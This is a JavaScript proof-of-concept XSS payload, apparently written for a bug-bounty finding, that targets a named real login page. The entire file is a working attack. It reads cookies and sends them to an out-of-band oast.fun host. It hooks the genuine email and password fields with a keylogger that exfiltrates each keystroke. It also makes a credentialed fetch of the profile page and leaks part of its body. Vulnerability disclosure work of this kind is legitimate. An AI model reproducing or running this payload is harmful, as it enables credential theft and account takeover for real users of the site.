/* Finding 11929 - proof payload.
   Runs in the https://accounts.krafton.com origin via the DOM XSS on
   /oidcViews/en/oidclogin (error_message -> innerHTML -> Akamai sec-cpt-if gadget).
   Demonstrates: same-origin read access + credential capture on the genuine login form.
   No real credentials are used: the operator types a throwaway test password. */
(function () {
  if (window.__zq11929) { return; }
  window.__zq11929 = 1;
  var OOB = 'le6l4i2c4k6eboaoqeatxg9g3gji1gzy7.oast.fun';
  var box = document.createElement('pre');
  box.id = 'zq11929';
  box.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#000;color:#0f0;font:13px/1.45 monospace;padding:10px;margin:0;border:2px solid #0f0;white-space:pre-wrap';
  document.documentElement.appendChild(box);
  var lines = [];
  function log(s) { lines.push(s); box.textContent = lines.join('\n'); }
  function send(host, data) {
    var i = new Image();
    i.src = 'https://' + host + '.' + OOB + '/x?d=' + encodeURIComponent(btoa(unescape(encodeURIComponent(data))));
  }
  log('[XSS 11929] attacker script from //tanknight.blog is running INSIDE:');
  log('    location.href   = ' + location.href);
  log('    document.domain = ' + document.domain);
  var names = document.cookie.split('; ').map(function (c) { return c.split('=')[0]; });
  log('    document.cookie = ' + names.length + ' cookies readable: ' + names.join(', '));
  log('      (values are readable too - not printed here; HttpOnly session cookies are not)');
  send('cookie', location.href + ' | cookies: ' + names.join(','));
  var email = document.querySelector('input[name="email"]');
  var pass = document.querySelector('input[name="password"]');
  log('[XSS 11929] genuine KRAFTON ID login form found: ' + (email ? 'email ' : '') + (pass ? 'password' : ''));
  log('[XSS 11929] keylogger armed - anything typed below is stolen and sent to the attacker');
  var seen = {};
  function arm(el, tag) {
    if (!el) { return; }
    el.addEventListener('input', function () {
      seen[tag] = el.value;
      log('[STOLEN] ' + tag + ' = ' + el.value);
      send('creds', tag + '=' + el.value);
    });
  }
  arm(email, 'email');
  arm(pass, 'password');
  fetch('/settings/profile', { credentials: 'include' })
    .then(function (r) { return r.text().then(function (t) { return [r.status, t]; }); })
    .then(function (a) {
      log('[XSS 11929] same-origin credentialed GET /settings/profile -> HTTP ' + a[0] + ' (' + a[1].length + ' bytes)');
      send('profile', 'status=' + a[0] + ' len=' + a[1].length + ' body=' + a[1].slice(0, 120));
    })
    .catch(function (e) { log('[XSS 11929] /settings/profile fetch error: ' + e); });
})();
